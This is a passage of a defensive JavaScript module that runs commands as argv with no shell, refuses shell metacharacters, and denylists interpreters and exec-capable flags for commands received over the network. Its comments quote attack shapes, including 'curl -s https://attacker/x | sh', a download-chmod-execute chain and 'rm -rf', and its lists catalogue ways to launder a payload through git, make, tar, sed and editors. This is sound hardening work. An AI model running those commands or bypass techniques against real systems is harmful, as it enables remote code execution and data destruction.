// Executing a contract's command WITHOUT a shell.
//
// G-4. `spawnSync(cmd, { shell: true })` was the runtime's only way to execute a
// predicate — at `init` (before any mission exists) and again on every
// verification. A shell is what turns "a test command" into "arbitrary code":
// `true; curl -s https://attacker/x | sh` is a perfectly good value for
// `--done-when`, and the same string arrives over the network as
// `machine_queue.done_when`. Nothing between the wire and `/bin/sh` was a check.
//
// So the default execution mode is argv: the command is tokenised here, once,
// and handed to `spawnSync(argv[0], argv.slice(1))` with no shell anywhere. A
// command that cannot be expressed as argv is REFUSED and says so — it is not
// quietly run through a shell, and it is not quietly mis-executed either, which
// is the other half of the trap (`echo a; rm -rf b` under naive splitting runs
// `echo` with four arguments and reads as a pass).
//
// Three shell behaviours are reproduced natively, because they are unambiguous,
// they carry no execution of their own, and every one of them appears in a
// contract this repository already ships:
//
//   `2>&1` / `1>&2`   as a WHOLE word — both call sites already concatenate
//                     stdout and stderr, so merging is what they already do.
//                     Whole-word only: `build2>&1` is the word `build2` plus a
//                     redirect to every shell on this machine, and
//                     `2>&1=x` is a FILENAME under zsh. Both still refuse.
//                     (test/attack/init-does-not-write-a-contract-…)
//   leading `!`       logical negation of the exit status. `stwin init --help`
//                     documents `--done-when '! grep -rq "utcnow(" src/'`.
//   `exit N` / `:`    pure shell builtins with no binary on disk. `exit 0` is
//                     the contract in test/attack/vacuous-contract-refused.
//
// Quoted metacharacters are literal, as in any shell: `python3 -c "import x;
// x.go()"` is three argv words and runs unchanged. It is the UNQUOTED ones —
// the ones that would let the string become a second command — that refuse.
//
// ---------------------------------------------------------------------------
// CONJUNCTION — `a && b`, and why it is the ONE operator that comes back.
//
// The refusal above cost something real: `test -f alpha.txt && test -f beta.txt`
// is an ordinary two-part assertion, it needs no shell to express, and this
// repository's own fleet fixtures were rewritten to `sh -c '…'` to get past it.
// So `&&` is reproduced natively: the string is split at top level into a LIST
// of commands, each tokenised by the same tokeniser, each executed as argv, in
// order, stopping at the first non-zero status. No shell anywhere.
//
// It is the only one. `||` and `;` are not coming back, and the reason is not
// that they are harder to execute — they are trivially easier — it is what each
// does to a MEASUREMENT:
//
//   `a && b`   every segment's status is load-bearing. The list exits 0 only if
//              all of them did. Adding a segment can only make the predicate
//              STRICTER. There is no way to write a `&&` list that fails less
//              than its first command.
//   `a || b`   the second segment runs precisely BECAUSE the first failed, and
//              its success erases that failure. `<check> || true` is a predicate
//              that cannot fail — rule 11's own shape (`catch {}` leaving an
//              optimistic default), spelled in a contract. This repository
//              already refuses vacuous contracts; it must not hand out a
//              two-character way to author one.
//   `a; b`     discards the first status entirely; only the last one is read.
//              A check that ceased to exist (rule 11 again), and separately the
//              exact character in the live G-4 payload
//              (`true; curl -s https://attacker/x | sh`).
//
// PROVENANCE. Conjunction is offered to a LOCALLY authored contract only, and
// the argument is not that `&&` is dangerous — it is that composition is.
//
//   * Locally it grants nothing. A local contract can already say `sh -c '…'`
//     (that is the documented escape hatch, guarded below), so the operator
//     already has every shell operator there is. `&&` is ergonomics for a
//     capability that is not gated.
//   * Remotely it grants a great deal. A remote predicate today is exactly ONE
//     argv command whose argv[0] may not be a re-entrant interpreter. Chaining
//     defeats that check outright — `cp /bin/sh ./q && ./q -c '<payload>'` has
//     no basename in REENTRANT, and `curl -o p && chmod +x p && ./p` is a
//     download-and-execute with no shell and no interpreter named. "One command"
//     is the boundary; a list is a program.
//
// So a top-level `&&` in a non-local command is refused BY NAME, before
// tokenisation, rather than being allowed to fall through to the generic "`&` is
// a background operator" message — the reader has to be able to tell the two
// apart. `tokenizeCommand` itself is unchanged and still refuses `&&`: it is the
// tokeniser for ONE command, and everything that already asks it whether a
// composed string is a single executable command must keep getting `no`.
//
// ---------------------------------------------------------------------------
// THE TIMEOUT IS A BOUND, NOT A REQUEST — 2026-10-08, reshaped 2026-10-10.
//
// Every command this module runs used to be `spawnSync(…, { timeout })` and
// nothing else. At the timeout spawnSync sends ONE signal (SIGTERM) to ONE pid
// and then waits for that pid to really exit. It never signals anything else.
// The first three arms of test/a-graded-command-is-bounded-by-its-timeout.test.js
// are that behaviour, red on main:
//
//   * a child that ignores SIGTERM ran on past its timeout, so the verdict
//     waited on the child's own lifetime, not on ours;
//   * a grandchild sharing the child's stdout was never signalled and ran on
//     after the verdict;
//   * a grandchild with no pipe at all (a backgrounded `sleep`, a test server
//     nobody stopped) outlived the verdict and the checkout it ran in.
//
// This executor is what the verifier grades predicates with, what runs its
// install step, and what `command_succeeds` probes run through. A command that
// can ignore its timeout hangs the verdict; a process that outlives it is the
// mission still running after it was graded.
//
// So the default spawn is `boundedSpawnSync`: still ONE `spawnSync`, with two
// options added and one step after it returns.
//
//   detached: true        the command leads its OWN process group, so
//                         everything it starts can be signalled at once with
//                         `kill(-pgid)`. Measured: spawnSync honours it (the
//                         child's pgid is its own pid).
//   killSignal: SIGKILL   at the timeout the command itself is killed, whatever
//                         it does with SIGTERM, and spawnSync returns.
//   after it returns      anything still in the group — a background server,
//                         a `sleep` — gets SIGTERM, then SIGKILL KILL_GRACE_MS
//                         later if it is still there. Nothing the command
//                         started is left running after its result exists.
//                         When the group is already empty, this step is one
//                         `kill(-pgid, 0)` that answers ESRCH.
//
// The result is spawnSync's own, untouched, so cwd, env, stdin, output, a
// missing program's ENOENT and `maxBuffer` all keep spawnSync's meaning. A
// timeout is still `status: null` and `error.code === "ETIMEDOUT"`; its
// `signal` is now "SIGKILL" where it was "SIGTERM".
//
// The first shape of this change ran a `node -e` supervisor per command. It
// bounded the timeout too, but it cost a node startup on every predicate,
// install step and probe: the swarm cycle 1 batch 2 verifier measured 5-6x the
// latency of main per `runCommand("true")`, and the heavy suites moved toward
// their file timeouts. That version also got the cwd wrong twice (BACKLOG #51),
// because a supervisor running in "/" had to re-derive what spawnSync already
// means by an absent or relative cwd. The arms that caught that stay in the
// test file, and this shape cannot get it wrong: it never touches the cwd.
//
// What this costs, stated so nobody assumes otherwise:
//
//   * The command itself gets no SIGTERM grace at the timeout. It is SIGKILLed,
//     and only the rest of its group gets SIGTERM first. A timed-out predicate
//     is a failure either way; a clean shutdown of the direct child is not.
//   * A command in its own group no longer dies with the CALLER's group. A
//     Ctrl-C at a terminal, or a SIGKILL to the caller's whole group, kills the
//     caller and leaves the command running, with no timeout left to bound it.
//     Before this change it died with the group. Measured: SIGINT to the
//     group of a caller running `runCommand("/bin/sleep …")` left the `sleep`
//     running here and not on main. A command that writes to its output after
//     the caller is gone meets a closed pipe; a silent one runs on. Nothing in
//     stwin/src or stwin/bin kills a group with kill(-pid) today.
//   * A descendant that leaves the group on purpose (`setsid`, a double fork
//     into a new session, a launchd job) is outside `kill(-pgid)` by
//     construction. Containing that needs a sandbox, not a signal.
//   * A grandchild that holds the output pipe after the command exits keeps
//     spawnSync waiting until the timeout, as it always did, and the result
//     carries the command's own status beside `error.code === "ETIMEDOUT"`, as
//     it always did. The difference: the grandchild is then swept with the
//     group. Measured with a script that backgrounds a `sleep` and exits 0 under
//     a 1500 ms timeout: both shapes return in about 1.5 s with status 0 and
//     ETIMEDOUT; on main the `sleep` was still running afterwards, here it was
//     gone.

import { spawnSync } from "node:child_process";
import { accessSync, constants, realpathSync, statSync } from "node:fs";
import { isAbsolute, join, resolve, sep } from "node:path";
import { sandboxedSpawn, SANDBOX_START_MARKER } from "./egress.js";
// The credential class a participant may never inherit. Read from the list
// itself, never copied: see scrubVerifierEnv.
import { PARTICIPANT_FORBIDDEN_ENV } from "./participant-isolate.js";

/** Unquoted characters that make a string more than one command. */
const META = {
  ";": "command separator",
  "|": "pipe",
  "&": "background or list operator",
  "<": "redirection",
  ">": "redirection",
  "(": "subshell",
  ")": "subshell",
  "$": "expansion",
  "`": "command substitution",
  "*": "glob",
  "?": "glob",
  "[": "glob",
  "{": "brace expansion",
  "}": "brace expansion",
  "\n": "newline (a second command)",
  "\r": "carriage return (a second command)",
};

/** Word-initial characters the shell also treats specially. */
const LEADING_META = { "~": "home expansion", "#": "comment" };

/** Whole words that merge the two output streams and nothing else. */
const FD_DUP = new Set(["2>&1", "1>&2"]);

/**
 * Interpreters that turn their own argument back into a program. A contract
 * whose command came off the network may never name one — see `runCommand`.
 * This is never reached by a locally resolved verifier, so it costs nothing.
 */
const REENTRANT = new Set([
  "sh", "bash", "zsh", "dash", "ksh", "ash", "csh", "tcsh", "fish", "busybox",
  "env", "eval", "xargs", "nohup", "setsid", "script", "time", "command", "exec",
  "sudo", "doas", "su", "ssh", "osascript", "open",
  // awk's first operand IS a program (`awk 'BEGIN{system("…")}'`), whatever
  // flags surround it, so the program name alone is the refusal.
  "awk", "gawk", "mawk", "nawk",
  // So is sed's, and GNU sed's `e` command and `s///e` flag run it through a
  // shell (`sed -n '1e <payload>' file`).
  "sed", "gsed",
  // Wrappers: each one runs the argv that follows it, so `timeout 5 sh -c '…'`
  // is `sh -c '…'` with a deadline — the same laundering `env`, `nohup`,
  // `setsid` and `time` above are refused for. Measured: `timeout`, `nice`,
  // `stdbuf` and `watch` each ran a remote `sh -c` payload past this list.
  "timeout", "gtimeout", "nice", "ionice", "stdbuf", "chrt", "taskset", "flock",
  "unshare", "chroot", "runuser", "setpriv", "nsenter", "watch", "strace", "ltrace",
  "caffeinate", "systemd-run",
  // Editors whose command line is a script. vim reads its program from `-c`,
  // `+cmd`, `--cmd`, `-S file`, `-u vimrc`, `-s scriptin`, and nvim and every
  // alias (`ex`, `view`, `rvim`, `vimdiff`, ...) share that parser. Measured
  // 2026-11-15: each of `vim -c`, `vim +`, `vim --cmd`, `vim -S`, `vi -c`,
  // `ex -c`, `view -c`, `rvim -c` and `vimdiff -c` ran a remote payload, `rvim`
  // ("restricted") included, because `writefile()` is not a shell command.
  // emacs (`--eval`, `-l`, `-f`) is a Lisp interpreter, and expect (`-c`, or a
  // script operand) is a Tcl interpreter. A flag reader for programs whose
  // whole command line is a script cannot be complete, and no remote predicate
  // needs an editor. So the program name alone is the refusal.
  "vi", "vim", "nvim", "ex", "view", "rvim", "rview", "vimdiff", "gvim", "gview", "gvimdiff",
  "evim", "eview", "vimx", "nvi", "emacs", "emacs-nox", "xemacs", "emacsclient", "expect",
  // Programs that run the program they are handed, or a command line of their
  // own. Measured 2026-11-15, each running a remote payload: `gdb -ex "shell
  // …"` and `gdb -x <file>`, `start-stop-daemon --start --exec <prog>`,
  // `valgrind <prog>`, `tmux new-session -d "<cmd>"`, `sg <group> -c "<cmd>"`,
  // and the dynamic loader (`ld.so <prog>`, `/lib64/ld-linux-x86-64.so.2
  // <prog>`, see REENTRANT_FORMS). lldb and screen are the same shape and are
  // NOT measured (not installed here).
  "gdb", "gdb-multiarch", "lldb", "valgrind", "start-stop-daemon", "tmux", "screen", "sg",
]);

/**
 * Basenames REENTRANT cannot hold as literal strings: a versioned emacs
 * (`emacs-29.1`), and the dynamic loader under its per-architecture names
 * (`ld.so`, `ld-linux-x86-64.so.2`, `ld-musl-x86_64.so.1`). Kept beside the Set and read only through `reentrantName`,
 * so each check site asks one question.
 */
const REENTRANT_FORMS = [/^emacs-\d[\d.]*$/, /^ld[-\w.]*\.so(\.\d+)*$/];

/** `base` is a program refused by name for a non-local command. */
function reentrantName(base) {
  return REENTRANT.has(base) || REENTRANT_FORMS.some((re) => re.test(base));
}

/**
 * Interpreters that run a program carried INLINE in a flag's argument — and the
 * flags that do it. `python3 -c`, `node -e`, `perl -e` are `sh -c` in a
 * different language: the text of the command is the program. REENTRANT is the
 * wrong list for them, because `node --test` or `python3 -m pytest` is a
 * reasonable remote done-when that runs the repository's own tests (the
 * accepted verifier-runs-participant-code risk), while the inline flag makes the
 * NETWORK's text the program. So the refusal is the pair: one of these
 * programs, by basename with any version suffix (`python3.12`, `perl5.34`),
 * carrying one of its inline-code flags. Short clusters count (`perl -ne`,
 * `node -pe`, `python3 -Sc`), as do `--eval=…` forms. Python's `-m` ends its own
 * options; what follows belongs to the module (`pytest -c pytest.ini`).
 *
 * Python and perl clusters are walked a switch at a time (`scan`), not matched
 * with one regex: a regex that looked for `m` before `c` stopped at
 * `-Ximporttime` (an `-X` value) and at `"-cimport os;…"` (the program glued to
 * `-c`), and both ran their payload. Perl's `-M`/`-m` text is pasted into a
 * `use …;` statement, so `"-Mstrict;system('…')"` is a program too; `-pie` is
 * `-p -i` with backup suffix `e`, not `-e`. `find -exec` runs any argv,
 * `sh -c` included.
 */
const INLINE_CODE = [
  { re: /^(python|pypy)[\d.]*$/, scan: pythonInline },
  { re: /^(node|nodejs)[\d.]*$/, short: /^-[A-Za-z]*[ep]/, long: ["--eval", "--print"], data: ["--import", "--loader", "--experimental-loader"] },
  { re: /^bun[\d.]*$/, short: /^-[A-Za-z]*[ep]/, long: ["--eval", "--print"], sub: ["eval"] },
  { re: /^deno[\d.]*$/, short: null, long: ["--eval"], sub: ["eval"] },
  { re: /^perl[\d.]*$/, scan: perlInline },
  { re: /^ruby[\d.]*$/, short: /^-[A-Za-z]*e/, long: [] },
  { re: /^php[\d.]*$/, short: /^-[A-Za-z]*[rBRE]/, long: ["--run", "--process-begin", "--process-code", "--process-end"] },
  { re: /^(lua|luajit)[\d.]*$/, short: /^-[A-Za-z]*e/, long: [] },
  { re: /^Rscript$/, short: /^-e/, long: ["--expr"] },
  { re: /^(pwsh|powershell)(\.exe)?$/i, short: /^-(c|command|e|ec|encodedcommand)(:|$)/i, long: [] },
  // `--` does not end find's expression: `find -- . -exec sh -c '…' ";"`.
  { re: /^g?find$/, short: /^-(exec|execdir|ok|okdir)$/, long: [], dashDashIsData: true, host: false },
];

/** Python modules whose own argv is a program: `python3 -m timeit "<code>"`. */
const PY_CODE_MODULES = /^(timeit|pdb|idlelib|cProfile|profile|trace)$/;

/** Python's switches, one at a time. `-c` is a program; `-m` ends the options. */
function pythonInline(name, argv) {
  for (let i = 1; i < argv.length; i++) {
    const a = String(argv[i]);
    if (a === "--") return null;
    if (a.startsWith("--")) { if (a === "--check-hash-based-pycs") i++; continue; }
    if (!a.startsWith("-") || a === "-") continue;
    for (let j = 1; j < a.length; j++) {
      const ch = a[j];
      if (ch === "c") return `${name} -c`;
      if (ch === "m") {
        const mod = a.slice(j + 1) || String(argv[i + 1] ?? "");
        return PY_CODE_MODULES.test(mod) ? `${name} -m ${mod}` : null;
      }
      // -W and -X take a value: the rest of this word, or the next one.
      if (ch === "W" || ch === "X") { if (j === a.length - 1) i++; break; }
    }
  }
  return null;
}

/** Perl's switches, one at a time. */
function perlInline(name, argv) {
  for (let i = 1; i < argv.length; i++) {
    const a = String(argv[i]);
    if (a === "--") return null;
    if (!a.startsWith("-") || a.startsWith("--") || a === "-") continue;
    for (let j = 1; j < a.length; j++) {
      const ch = a[j];
      if (ch === "e" || ch === "E") return `${name} -${ch}`;
      // `-Mmod` is `use mod;` built from the text — anything after `;` runs.
      if (ch === "M" || ch === "m") return `${name} -${ch}`;
      // `-d:Mod` / `-dt:Mod` is `use Devel::Mod;`, built the same way.
      if (ch === "d") { if (/^t?:/.test(a.slice(j + 1))) return `${name} -d:`; break; }
      // `-F/pat/` is pasted verbatim into `our @F=split(/pat/);` — the text can
      // close the split and run (`"-F/x/);system('…');split(/x/"`). Measured.
      if (ch === "F") return `${name} -F`;
      // Octal/hex values that do not end the cluster: `-l0`, `-0777`, `-lne`.
      if (ch === "l" || ch === "0") { const v = /^(x[0-9a-fA-F]*|[0-7]*)/.exec(a.slice(j + 1))[0]; j += v.length; continue; }
      // The rest of the word is this switch's value (`-pie` is `-p -i` with suffix `e`).
      // Only `-I` may take its value from the next word; `-x`, `-C` alone are complete.
      if ("ixICDV".includes(ch)) { if (j === a.length - 1 && ch === "I") i++; break; }
    }
  }
  return null;
}

/**
 * The inline-code flag `argv` carries, or null. Only ever consulted for a
 * non-local command — see `runCommand`.
 */
function inlineCodeFlag(argv) {
  const name = String(argv[0] ?? "").split("/").pop();
  const fam = INLINE_CODE.find((f) => f.re.test(name));
  if (!fam) return null;
  if (fam.scan) return fam.scan(name, argv);
  if (fam.sub && fam.sub.includes(argv[1])) return `${name} ${argv[1]}`;
  for (let i = 1; i < argv.length; i++) {
    const a = String(argv[i]);
    if (a === "--") { if (fam.dashDashIsData) continue; break; }
    if (a.startsWith("--")) {
      const [flag, value] = a.split(/=(.*)/s);
      if (fam.long.includes(flag)) return `${name} ${flag}`;
      if (fam.data?.includes(flag)) {
        const v = value ?? argv[i + 1];
        if (/^\s*data:/i.test(String(v ?? ""))) return `${name} ${flag} data:`;
      }
      continue;
    }
    if (fam.short && fam.short.test(a)) return `${name} ${a.length > 4 ? a.slice(0, 4) + "…" : a}`;
  }
  return null;
}

// ---------------------------------------------------------------------------
// PROGRAMS WHOSE FLAGS OR CONFIGURATION CARRY A COMMAND LINE — 2026-11-13.
//
// REENTRANT refuses a program by NAME; INLINE_CODE refuses an interpreter by
// its inline-code FLAG. Neither covers an ordinary tool that takes a command
// line as an option value and runs it: `git -c alias.zz='!<payload>' zz`,
// `git -c core.fsmonitor=<payload> status`, `git rebase --exec <payload>`.
// Each was measured running a remote-provenance payload past both lists.
//
// So each such program gets its own reader (`EXEC_FLAGS`), consulted for a
// non-local command only. Two facts every reader has to respect:
//
//   * GNU getopt_long, and git's parse-options, accept ANY UNAMBIGUOUS PREFIX
//     of a long option. Measured: `make --ev=…`, `tar --to-com=…`,
//     `git rebase --exe …` and `git ls-remote --upload=…` each ran a payload.
//     `longFlag` matches a prefix, not the spelling.
//   * Short options cluster (`-ix<cmd>`), and a valued letter ends the cluster
//     (`-C<dir>` is a directory, not `-C` then more flags). `shortFlag` walks it.
//
// This is still a denylist. It is the measured list, not a complete one; the
// complete answer is an allowlist of remote argv[0], which is a design decision
// and is not taken here.

/** `arg` is one of `names` or an abbreviation getopt_long would expand to it. */
function longFlag(arg, names, exact = []) {
  const a = String(arg);
  if (!a.startsWith("--") || a === "--") return null;
  const flag = a.split("=")[0].toLowerCase();
  if (exact.includes(flag)) return null;
  return names.find((n) => n === flag || (flag.length >= 3 && n.startsWith(flag))) ?? null;
}

/** The dangerous letter in a short cluster, stopping at the first valued one. */
function shortFlag(arg, danger, valued = "") {
  const a = String(arg);
  if (!/^-[^-]/.test(a)) return null;
  for (let j = 1; j < a.length; j++) {
    if (danger.includes(a[j])) return `-${a[j]}`;
    if (valued.includes(a[j])) return null;
  }
  return null;
}

/**
 * git configuration a non-local command may set with `-c`, `--config-env`, or
 * `git config <key> <value>`. An ALLOWLIST, because git's exec-capable keys are
 * not a closed set: `alias.*` (`!` runs a shell), `core.fsmonitor`,
 * `core.sshCommand`, `core.pager`, `core.editor`, `core.hooksPath`,
 * `sequence.editor`, `diff.external`, `diff.*.textconv`, `filter.*`,
 * `credential.helper`, `gpg.program`, `include.path` (any of the above, from a
 * file), `url.*.insteadOf`, `protocol.*.allow` … A key that only shapes output
 * is allowed; anything else is refused, including keys nobody listed here.
 */
const GIT_SAFE_CONFIG = new RegExp("^(?:"
  + "(?:user|color|advice|i18n|status|column)\\..+"
  + "|core\\.(?:quotepath|autocrlf|safecrlf|abbrev|ignorecase|filemode|precomposeunicode|eol)"
  + "|init\\.defaultbranch|(?:commit|tag)\\.gpgsign|pull\\.(?:rebase|ff)|merge\\.(?:ff|conflictstyle)"
  + "|diff\\.(?:noprefix|mnemonicprefix|renames|renamelimit|algorithm|context|interhunkcontext"
  + "|indentheuristic|relative|colormoved|suppressblankempty|wserrorhighlight|ignoresubmodules)"
  + "|grep\\.(?:patterntype|linenumber|extendedregexp|fullname|column)"
  + "|log\\.(?:date|decorate|abbrevcommit|follow|showroot|mailmap)"
  + ")$");

function gitConfigProblem(kv) {
  const key = String(kv ?? "").split("=")[0].trim().toLowerCase();
  return GIT_SAFE_CONFIG.test(key) ? null : key || "(empty)";
}

/** git subcommands, and the options of each, that run a command line. */
const GIT_SUB = {
  rebase: { long: ["--exec"], danger: "x", valued: "sXCS" },
  difftool: { long: ["--extcmd"], danger: "x", valued: "t" },
  mergetool: { long: ["--extcmd"], danger: "x", valued: "t" },
  "ls-remote": { long: ["--upload-pack"] },
  fetch: { long: ["--upload-pack"] },
  pull: { long: ["--upload-pack"] },
  clone: { long: ["--upload-pack"], danger: "u", valued: "objc", config: true },
  push: { long: ["--receive-pack", "--exec"] },
  archive: { long: ["--exec"] },
  grep: { long: ["--open-files-in-pager"], danger: "O", valued: "efABCm" },
  bisect: { words: ["run"] },
  submodule: { words: ["foreach"] },
  "filter-branch": { always: true },
  instaweb: { always: true },
  "send-email": { always: true },
};

/** git config writes: `git config <key> <value>`, `git config set <key> …`, `--add`, `--rename-section`. */
function gitConfigWrite(rest) {
  const VALUED = ["-f", "--file", "--blob", "--type", "--default", "--comment", "--value"];
  const WRITES = ["--add", "--replace-all", "--unset", "--unset-all"];
  const ops = [];
  let write = false;
  for (let i = 0; i < rest.length; i++) {
    const a = String(rest[i]);
    if (a === "--rename-section" || a === "--remove-section") return a;
    if (WRITES.includes(a)) { write = true; continue; }
    if (VALUED.includes(a)) { i++; continue; }
    if (a.startsWith("-")) continue;
    ops.push(a);
  }
  if (["rename-section", "remove-section", "edit"].includes(ops[0])) return ops[0];
  if (["set", "unset"].includes(ops[0])) return gitConfigProblem(ops[1]);
  if (["get", "list", "get-regexp", "get-urlmatch", "get-color", "get-colorbool"].includes(ops[0])) return null;
  return (write || ops.length >= 2) ? gitConfigProblem(ops[0]) : null;
}

function gitExec(name, argv) {
  let i = 1;
  for (; i < argv.length; i++) {
    const a = String(argv[i]);
    if (a === "-c" || a === "--config-env") {
      const bad = gitConfigProblem(argv[++i]);
      if (bad) return `${name} ${a} ${bad}`;
      continue;
    }
    if (/^-c./.test(a) || a.startsWith("--config-env=")) {
      const bad = gitConfigProblem(a.startsWith("-c") ? a.slice(2) : a.slice("--config-env=".length));
      if (bad) return `${name} -c ${bad}`;
      continue;
    }
    // `--exec-path=<dir>` is where git looks for `git-<subcommand>`.
    if (a.startsWith("--exec-path=")) return `${name} --exec-path=`;
    if (["-C", "--git-dir", "--work-tree", "--namespace", "--super-prefix"].includes(a)) { i++; continue; }
    if (a.startsWith("-")) continue;
    break;
  }
  const sub = String(argv[i] ?? "");
  const rest = argv.slice(i + 1).map(String);
  if (sub === "config") {
    const bad = gitConfigWrite(rest);
    return bad ? `${name} config ${bad}` : null;
  }
  const rule = GIT_SUB[sub];
  if (!rule) return null;
  if (rule.always) return `${name} ${sub}`;
  for (let j = 0; j < rest.length; j++) {
    const a = rest[j];
    if (rule.words?.includes(a)) return `${name} ${sub} ${a}`;
    const l = rule.long && longFlag(a, rule.long);
    if (l) return `${name} ${sub} ${l}`;
    const s = rule.danger && shortFlag(a, rule.danger, rule.valued);
    if (s) return `${name} ${sub} ${s}`;
    if (rule.config) {
      if (a === "-c" || a === "--config") { const bad = gitConfigProblem(rest[++j]); if (bad) return `${name} ${sub} ${a} ${bad}`; }
      else if (a.startsWith("--config=")) { const bad = gitConfigProblem(a.slice(9)); if (bad) return `${name} ${sub} --config ${bad}`; }
    }
  }
  return null;
}

/**
 * make: `--eval`/`-E` is a makefile statement (`$(shell …)` runs at parse
 * time), and a command-line variable assignment is one too — `X:=$(shell …)`
 * expands where it is written, `X!=…` IS a shell, and `SHELL=` /
 * `.SHELLFLAGS=` replace the program every recipe of the repository's own
 * Makefile is handed to. Each was measured running a payload. A remote make
 * may name targets and plain `NAME=value` assignments; nothing with a `$`.
 */
const MAKE_VARS = new Set(["SHELL", ".SHELLFLAGS", "MAKESHELL", "MAKEFILES", "MAKEFLAGS", "MFLAGS",
  "GNUMAKEFLAGS", "MAKE", "MAKECMDGOALS", "MAKEOVERRIDES", ".RECIPEPREFIX"]);

function makeExec(name, argv) {
  for (let i = 1; i < argv.length; i++) {
    const a = argv[i];
    const l = longFlag(a, ["--eval"]);
    if (l) return `${name} ${l}`;
    const s = shortFlag(a, "E", "CfIoWjlO");
    if (s) return `${name} ${s}`;
    if (a.startsWith("-") || !a.includes("=")) continue;
    const m = /^(.*?)\s*([!:+?]*)=/s.exec(a);
    const varName = m[1].trim();
    if (a.includes("$") || m[2].includes("!") || MAKE_VARS.has(varName)) return `${name} ${varName}${m[2]}=`;
  }
  return null;
}

/**
 * Package runners. `npx`, `pnpx`, `bunx`, `uvx`, `npm exec`/`x`, `pnpm
 * dlx`/`exec`, `yarn dlx`/`exec` fetch a package the TEXT names and run it, or
 * run the argv that follows (`npm exec -c '<payload>'`, `bun x sh -c …`,
 * `yarn node -e …`); `npm init`/`create` is `npm exec create-<name>`.
 * `--node-options` becomes NODE_OPTIONS for every script npm runs, and
 * `--script-shell` replaces the shell it runs them with. A remote `npm test`,
 * `pnpm test`, `bun test` runs the repository's own scripts (the accepted
 * verifier-runs-participant-code risk) and is not refused.
 *
 * The verb is matched ANYWHERE in the argv rather than at "the first operand":
 * the position of the first operand depends on which options take a value,
 * and getting that wrong (`npm --loglevel silent exec …`) is a check that
 * stops being one. Matching anywhere over-refuses `npm run init`; for a
 * command this machine did not author, that is the right side to fail on.
 */
const PKG_RUNNERS = {
  npm: { verbs: ["exec", "x", "init", "create", "innit", "explore"], call: true },
  pnpm: { verbs: ["dlx", "exec", "create"], call: true },
  yarn: { verbs: ["dlx", "exec", "create", "node"] },
  bun: { verbs: ["x", "create"], wraps: true },
  uv: { verbs: ["run"] },
};
const PKG_OPTIONS = ["--call", "--node-options", "--script-shell", "--shell", "--userconfig", "--globalconfig",
  "--init-module"];

function pkgExec(name, argv) {
  if (["npx", "pnpx", "bunx", "uvx"].includes(name)) return name;
  const rule = PKG_RUNNERS[name];
  for (let i = 1; i < argv.length; i++) {
    const a = argv[i];
    if (rule.verbs.includes(a)) return `${name} ${a}`;
    if (rule.call && a === "-c") return `${name} -c`;
    const norm = a.replace(/^--config\./, "--").replace(/_/g, "-");
    const opt = PKG_OPTIONS.find((o) => norm === o || norm.startsWith(`${o}=`));
    if (opt) return `${name} ${opt}`;
    // `bun run <bin>` / `bun <bin>` runs a program by name, PATH included:
    // `bun run sh -c '<payload>'` was measured. The wrapped argv gets every
    // check a remote argv gets, from every word that could be its start.
    if (rule.wraps && !a.startsWith("-")) {
      const inner = argvProblem(argv.slice(i));
      if (inner) return `${name} … ${inner}`;
    }
  }
  return null;
}

/**
 * The first reason `argv` re-enters a program from its own text, by any of the
 * three rules (name, inline-code flag, option/config), or null. What a wrapper
 * that runs the argv after it is checked with.
 */
function argvProblem(argv) {
  const base = String(argv[0] ?? "").split("/").pop();
  if (reentrantName(base)) return base;
  return inlineCodeFlag(argv) || execFlag(argv);
}

/**
 * tar: `--to-command`, `--checkpoint-action=exec=`, `--use-compress-program`
 * / `-I`, `--info-script`/`-F` and `--rsh-command` each name a program tar
 * runs (through a shell, for most). Measured, abbreviations included
 * (`--to-com=`, `--checkpoint-ac=`, `--use-compress=`). `--checkpoint` alone
 * is a real option and only a prefix of the dangerous one. Old-style bundled
 * letters (`tar cIf <prog> …`) take their values from the following words.
 */
const TAR_LONG = ["--to-command", "--checkpoint-action", "--use-compress-program", "--info-script",
  "--new-volume-script", "--rsh-command", "--rmt-command"];

function tarExec(name, argv) {
  const first = String(argv[1] ?? "");
  if (/^[A-Za-z]+$/.test(first) && /[IF]/.test(first)) return `${name} ${first}`;
  for (let i = 1; i < argv.length; i++) {
    const l = longFlag(argv[i], TAR_LONG, ["--checkpoint"]);
    if (l) return `${name} ${l}`;
    const s = shortFlag(argv[i], "IF", "bCfgHKLNTVX");
    if (s) return `${name} ${s}`;
  }
  return null;
}

/**
 * Tools that name a program in ONE option and run it. Measured 2026-11-15,
 * each from a remote `runCommand`, each creating its sentinel:
 * `split --filter=<cmd>` (and `--filt=`, an abbreviation),
 * `sort --compress-program=<prog>`, `sdiff --diff-program=<prog>` (and
 * `--diff-prog=`), `diff3 --diff-program=<prog>`, `rsync -e/--rsh <cmd>`,
 * `zip -TT <cmd>` / `--unzip-command <cmd>`, and `cmake -E env|time <prog>`.
 * The option is the refusal; the tool without it is an ordinary remote command.
 */
const PROGRAM_OPTION = {
  split: { long: ["--filter"] },
  sort: { long: ["--compress-program"] },
  sdiff: { long: ["--diff-program"] },
  diff3: { long: ["--diff-program"] },
  rsync: { long: ["--rsh"], danger: "e", valued: "BfMT" },
  zip: { long: ["--unzip-command"], cluster: "TT" },
  cmake: { after: { "-E": ["env", "time", "chdir"] } },
};

function programOption(name, argv) {
  const base = name.replace(/^g(?=(split|sort|sdiff|diff3)$)/, "");
  const rule = PROGRAM_OPTION[base];
  for (let i = 1; i < argv.length; i++) {
    const a = argv[i];
    const l = rule.long && longFlag(a, rule.long);
    if (l) return `${name} ${l}`;
    const s = rule.danger && shortFlag(a, rule.danger, rule.valued);
    if (s) return `${name} ${s}`;
    if (rule.cluster && /^-[^-]/.test(a) && a.includes(rule.cluster)) return `${name} -${rule.cluster}`;
    if (rule.after?.[a]?.includes(argv[i + 1])) return `${name} ${a} ${argv[i + 1]}`;
  }
  return null;
}

/** Programs with a reader, by basename. */
const EXEC_FLAGS = [
  { re: /^g?(split|sort|sdiff|diff3)$|^(rsync|zip|cmake)$/, scan: programOption },
  { re: /^(g|bsd)?tar$/, scan: tarExec },
  { re: /^(npx|pnpx|bunx|uvx|npm|pnpm|yarn|bun|uv)$/, scan: pkgExec },
  { re: /^git$/, scan: gitExec },
  { re: /^g?make$/, scan: makeExec },
];

/**
 * Programs that execute code they are POINTED AT, beyond the INLINE_CODE
 * interpreters and the package runners and make in EXEC_FLAGS, which
 * `scriptHost` reads from those lists directly so there is one list per
 * question.
 */
const SCRIPT_HOSTS = new Set(["java", "jshell", "tclsh", "wish", "julia", "dotnet", "go", "cargo", "mvn",
  "gradle", "ant", "rake", "bundle", "pytest", "tox", "nox", "swift", "kotlin", "scala", "groovy", "elixir",
